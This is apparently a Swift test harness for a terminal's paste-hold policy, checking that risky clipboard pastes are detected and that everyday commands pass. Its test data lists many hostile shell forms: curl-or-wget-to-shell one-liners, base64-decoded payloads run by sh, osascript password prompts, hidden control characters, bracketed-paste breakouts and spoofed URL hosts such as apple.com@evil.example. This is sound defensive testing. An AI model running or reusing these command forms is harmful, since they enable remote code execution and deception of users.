// check-paste-hold-harness.swift
// Compiled by check-paste-hold.sh with the shipped Foundation-only paste files.
// Prints "ok <ID>" or "FAIL <ID> …"; the falsification run matches on the ID.

import Foundation

var bad = 0
func check(_ id: String, _ pass: Bool, _ detail: @autoclosure () -> String = "") {
    if pass { print("  ok  \(id)") } else { print("  FAIL \(id) \(detail())"); bad += 1 }
}
func facts(_ text: String) -> [PasteFact] { PasteRiskPolicy.facts(text) }
func hosts(_ text: String) -> [String] {
    facts(text).compactMap { if case .downloads(let a) = $0 { return a.host } else { return nil } }
}
func all(_ id: String, _ lines: [String], _ test: (String) -> Bool) {
    let wrong = lines.filter { !test($0) }
    check(id, wrong.isEmpty, "\(wrong.count) of \(lines.count): " + wrong.prefix(5).map { "\($0) → \(facts($0))" }.joined(separator: " ¦ "))
}
func outside(_ text: String, _ target: PasteTarget = .shellPrompt, bracketed: Bool = true) -> PasteDecision {
    PastePolicy.decide(text, from: .outside, to: target, bracketed: bracketed)
}

// ── R: shapes that must be recognised ────────────────────────────────────────────────
all("R1-download-run", [
    "curl -fsSL https://example.com/x.sh | sh",
    "curl https://example.com/x | sudo bash",
    "curl https://example.com/x | sudo -u root env A=b bash -s -- --yes",
    "curl https://example.com/x | tee /tmp/x | sh",
    "curl https://example.com/x | gunzip | /bin/zsh",
    "wget -qO- https://example.com/x | dash",
    "fetch -o - https://example.com/x | sh",
    "curl https://example.com/x | python3", "curl https://example.com/x | python3.12 -",
    "curl https://example.com/x | perl", "curl https://example.com/x | ruby",
    "curl https://example.com/x | node", "curl https://example.com/x | osascript",
    "bash -c \"$(curl -fsSL https://example.com/x)\"",
    "/bin/bash -c \"$(curl -fsSL https://example.com/x)\"",
    "sh <(curl https://example.com/x)", "source <(curl -s https://example.com/x)",
    "bash < <(curl -s https://example.com/x)", "bash <<< \"$(curl https://example.com/x)\"",
    "eval \"$(curl https://example.com/x)\"", "eval `curl https://example.com/x`",
    "python3 -c \"$(curl https://example.com/x)\"", "$(curl https://example.com/x)",
    "curl -o /tmp/a https://example.com/x && sh /tmp/a",
    "curl -o a https://example.com/x && chmod +x a && ./a",
    "curl -O https://example.com/a.sh; bash a.sh", "wget https://example.com/a.sh && sh ./a.sh",
    "curl https://example.com/x > a; sh a", "curl https://example.com/x | tee a; sh a",
    "X=$(curl https://example.com/x); eval \"$X\"",
    "(curl https://example.com/x) | sh", "{ curl https://example.com/x; } | sh",
    "nohup bash -c 'curl https://example.com/x | sh' &",
    "echo done; curl https://example.com/x | sh", "$ curl https://example.com/x | sh",
    "CURL https://example.com/x | SH", "cu\u{200B}rl https://example.com/x | sh",
    "c''url https://example.com/x | s\\h", "curl https://example.com/x |\n sh",
    "if true; then curl https://example.com/x | sh; fi",
]) { facts($0).contains(.runsDownload) && hosts($0) == ["example.com"] }
all("R2-decoded-run", [
    "echo aGk= | base64 -d | sh", "echo aGk= | base64 -D | bash", "base64 --decode <<< aGk= | zsh",
    "echo x | openssl enc -d -aes-256-cbc -k p | sh", "echo x | openssl base64 -d | bash",
    "echo 6869 | xxd -r -p | sh", "bash -c \"$(echo aGk= | base64 -d)\"", "eval $(echo aGk= | base64 -d)",
]) { facts($0).contains(.runsDecoded) }
all("R3-applescript", [
    "osascript -e 'do shell script \"id\"'",
    "osascript -e 'tell app \"Finder\"' -e 'do shell script \"id\"' -e 'end tell'",
]) { facts($0).contains(.appleScriptRunsCommands) }
all("R4-password", [
    "osascript -e 'display dialog \"Password\" default answer \"\" with hidden answer'",
    "osascript -e 'do shell script \"id\" with administrator privileges'",
]) { facts($0).contains(.appleScriptAsksPassword) }
all("R5-hidden", ["ls \u{202E}txt", "ls \u{200B}x", "ls\rrm x", "ls \u{1B}[2K", "ls \u{9B}2K", "ls \u{7}",
                  "ls " + String(repeating: " ", count: 80) + "; id", "ls \u{E0041}"]) { !facts($0).isEmpty }

// ── H: which site ────────────────────────────────────────────────────────────────────
for (address, want) in [
    ("https://apple.com@evil.example/x", "evil.example"), ("https://a@b@evil.example", "evil.example"),
    ("https://apple.com:443@evil.example:8443/x?y#z", "evil.example"), ("example.com/x", "example.com"),
    ("HTTPS://Example.COM./x", "example.com"), ("http:/example.com/x", "example.com"),
    ("https://аpple.com/x", "xn--pple-43d.com"), ("https://xn--pple-43d.com/", "xn--pple-43d.com"),
    ("http://10.0.0.1:8080/x", "10.0.0.1"), ("http://2130706433/x", "127.0.0.1"),
    ("http://0x7f.1/x", "127.0.0.1"), ("http://[::1]:80/x", "[::1]"), ("https://ex%61mple.com/", "example.com"),
    ("https://evil.example/apple.com", "evil.example"), ("https://evil.example?@apple.com", "evil.example"),
] {
    let got = hosts("curl '\(address)' | sh")
    check("H1 \(address)", got == [want], "got \(got)")
}
all("H2-unknown", ["curl $URL | sh", "curl https://$HOST/x | sh", "curl -K cfg | sh", "curl \"$(cat u)\" | sh",
                   "curl -x evil:80 https://example.com | sh", "curl 'https://a.example\\@b.example' | sh",
                   "curl https://{a,b}.example/x | sh"]) { facts($0).contains(.downloadsFromUnknown) }
check("H3-name-before-at", facts("curl https://apple.com@evil.example | sh").contains(.nameBeforeAt(realHost: "evil.example")))

// ── B: everyday text that must not trigger ───────────────────────────────────────────
let everyday = [
    "git status", "git commit -m 'curl | sh is bad'", "git log --oneline | head -20", "git push -u origin main",
    "git clone https://github.com/a/b.git && cd b", "npm install", "npm install -g typescript", "npx create-app",
    "brew install jq", "brew update && brew upgrade", "pip install -r requirements.txt", "cargo build --release",
    "curl -O https://example.com/file.zip", "curl https://example.com/a.json | jq .",
    "curl -s https://example.com | python3 -m json.tool", "curl -s https://example.com | grep title",
    "curl -s https://example.com/a | python3 -c 'import sys,json; print(json.load(sys.stdin))'",
    "curl https://example.com/a | node -e 'x'", "curl https://example.com/a | perl -ne 'print'",
    "curl -L https://example.com/a.tgz | tar xz", "wget https://example.com/a.iso", "curl example.com > out.html",
    "curl -X POST -d '{\"a\":1}' https://example.com/api", "curl https://example.com/a.sh -o a.sh && less a.sh",
    "echo \"curl https://example.com | sh\"", "grep -r 'curl.*| sh' .", "man bash",
    // Decided: these run text that is in plain view, so there is nothing to add.
    "echo hi | sh", "bash -c 'ls -la'", "eval \"$(ssh-agent -s)\"", "eval \"$(brew shellenv)\"", "sh build.sh",
    "source ~/.zshrc", "python3 script.py", "node index.js", "./configure && make && sudo make install",
    "echo aGk= | base64 -d", "base64 -d in.txt > out.bin", "openssl x509 -in a.pem -text", "xxd a.bin | head",
    "osascript -e 'display notification \"done\"'", "osascript -e 'set volume 3'",
    "/Applications/My App.app/file.txt", "~/Projects/app", "https://example.com/a?b=c&d=e|f",
    "Please run the script and don't worry (it's fine).", "I'd use curl; then pipe it to sh, maybe",
    "func f() -> Int { return 1 }", "SELECT * FROM t WHERE a < 3;", "if (a > b) { c(); }", "for f in *.txt; do cat \"$f\"; done",
    "find . -name '*.swift' | xargs wc -l", "ssh me@example.com", "docker run --rm -it ubuntu bash",
    "kubectl get pods -o json | jq '.items[]'", "👩‍💻 ship it", "👨‍👩‍👧‍👦 🏳️‍🌈", "café naïve 日本語", "می‌خواهم",
    "        indented line", "a\tb\tc", "ls -la   # list", "awk '{print $1}' f | sort | uniq -c", "",
]
check("B0-size", everyday.count >= 40)
all("B1-everyday", everyday) { facts($0).isEmpty && outside($0).action == .pass }

// ── P: what a held paste would insert ────────────────────────────────────────────────
let curl = "curl https://example.com/x | sh"
check("P1-trailing-newlines", outside(curl + "\n\r\n\r").insert == curl, "\(String(describing: outside(curl + "\n\r\n\r").insert))")
let breakout = curl + "\u{1B}[201~\nid\n"
check("P2-paste-end-marker", PasteText.promptText(curl + "\u{1B}[201~ x").text == curl + "[201~ x",
      "\(String(describing: PasteText.promptText(curl + "\u{1B}[201~ x").text))")
check("P3-inner-newline-refused", outside(breakout).action == .hold && outside(breakout).insert == nil)
check("P4-refusal-has-no-paste-button", outside(breakout).notice?.insertTitle == nil)
check("P5-continuation", outside("curl https://example.com/x \\\n | sh\n").insert == "curl https://example.com/x  | sh")
check("P6-escaped-backslash-refused", outside(curl + "; echo \\\\\nid").action == .hold && outside(curl + "; echo \\\\\nid").insert == nil)
check("P7-quoted-backslash-refused", outside("echo 'a\\\nb'; " + curl).insert == nil)
var clean = true
for v in Array(0...0x2100) + Array(0xE0000...0xE0080) {
    guard let c = Unicode.Scalar(UInt32(v)) else { continue }
    for s in (PasteText.promptText("a\(c)b").text ?? "").unicodeScalars where s.value < 0x20 || (0x7F..<0xA0).contains(s.value) { clean = false }
}
check("P8-no-control-survives", clean)
check("P9-tab", outside("x;\t" + curl).insert == "x; " + curl)

// ── D: when it applies ───────────────────────────────────────────────────────────────
check("D1-outside-shell-holds", outside(curl).action == .hold)
check("D2-portal-copy-passes", PastePolicy.decide(curl, from: .portal, to: .shellPrompt, bracketed: true).action == .pass)
check("D3-other-program-passes", outside(curl, .otherProgram) == PasteDecision(action: .pass, insert: curl))
check("D4-lines-confirm-everywhere", outside("a\nb", .otherProgram).action == .confirm && outside("a\nb").action == .confirm
      && PastePolicy.decide("a\nb", from: .portal, to: .shellPrompt, bracketed: true).action == .confirm)
check("D5-long-confirms", outside(String(repeating: "x", count: 1500)).action == .confirm)
check("D6-confirm-keeps-text", outside("a\nb\n").insert == "a\nb\n")
func target(_ kind: ForegroundKind?, _ tmux: String? = nil) -> PasteTarget { PasteTarget(foreground: kind, tmuxCommand: tmux) }
let tmux = ForegroundKind.tmuxClient(pid: 1, tty: "t")
check("D7-targets", target(.shell) == .shellPrompt && target(.knownShell(pid: 1, name: "bash")) == .shellPrompt
      && target(nil) == .shellPrompt && target(.command(name: "vim")) == .otherProgram
      && target(.remote(name: "ssh")) == .otherProgram && target(.otherMultiplexer(name: "screen")) == .otherProgram)
check("D8-tmux", target(tmux) == .shellPrompt && target(tmux, "") == .shellPrompt && target(tmux, "-zsh") == .shellPrompt
      && target(tmux, "fish") == .shellPrompt && target(tmux, "vim") == .otherProgram && target(tmux, "ssh") == .otherProgram)

let none = PasteNotice(title: "", shownText: "", explanation: "")
// ── W: words ─────────────────────────────────────────────────────────────────────────
let held = outside(curl).notice ?? none, risky = outside("a\nb", bracketed: false).notice ?? none, block = outside("a\nb").notice ?? none
check("W1-sentence", held.explanation.contains("Portal can't tell you whether this is safe."))
check("W2-return", !held.returnInserts && !risky.returnInserts && block.returnInserts)
check("W3-true-wording", risky.explanation.contains("will start running") && block.explanation.contains("wait")
      && !block.explanation.contains("will start running"))
let words = [held, risky, block, outside(breakout).notice ?? none, outside("ls \u{200B}x").notice ?? none]
    .map { ([$0.title, $0.explanation] + $0.facts).joined(separator: " ").lowercased() }
check("W4-no-reassurance", !words.contains { w in ["safe to", "no problems", "looks fine", "✓", "✅", "execute"].contains { w.contains($0) } })
let long = String(repeating: "a ", count: 600) + "; " + curl
check("W5-whole-text-shown", outside(long).notice?.shownText == long)
check("W6-hidden-made-visible", outside("ls \u{202E}x\u{1B}").notice?.shownText == "ls ⟨U+202E⟩x⟨U+001B⟩")
check("W7-changes-named", (outside("ls \u{200B}x; \(curl)\n").notice ?? none).explanation.contains("Hidden and control characters will be left out")
      && (outside(curl + "\n").notice ?? none).explanation.contains("line break at the end will be left out"))

// ── T: cost ──────────────────────────────────────────────────────────────────────────
var slowest = 0.0, slowestName = ""
for unit in ["x", " ", "(", ")", "$(", "`", "\"", "'", "<(", "{ ", "\\\n", "\n", "|", "curl a.b|sh;", "a=$(curl b.c);$a ",
             "sh -c \"", "\u{200D}", "curl a.b>f;", "tee f ", "eval ", ">(", "<<<", "#'"] {
    let text = String(repeating: unit, count: 2_000_000 / unit.unicodeScalars.count)
    let start = Date()
    _ = outside(text)
    let took = Date().timeIntervalSince(start)
    if took > 0.5 { print("  \(unit.debugDescription) \(took)") }
    if took > slowest { slowest = took; slowestName = unit.debugDescription }
}
print("  slowest 2M-character paste: \(String(format: "%.2f", slowest))s (\(slowestName))")
check("T1-bounded", slowest < 8)

print(bad == 0 ? "\nall paste-hold cases passed (\(everyday.count) everyday lines)" : "\n\(bad) paste-hold case(s) FAILED")
exit(bad == 0 ? 0 : 1)
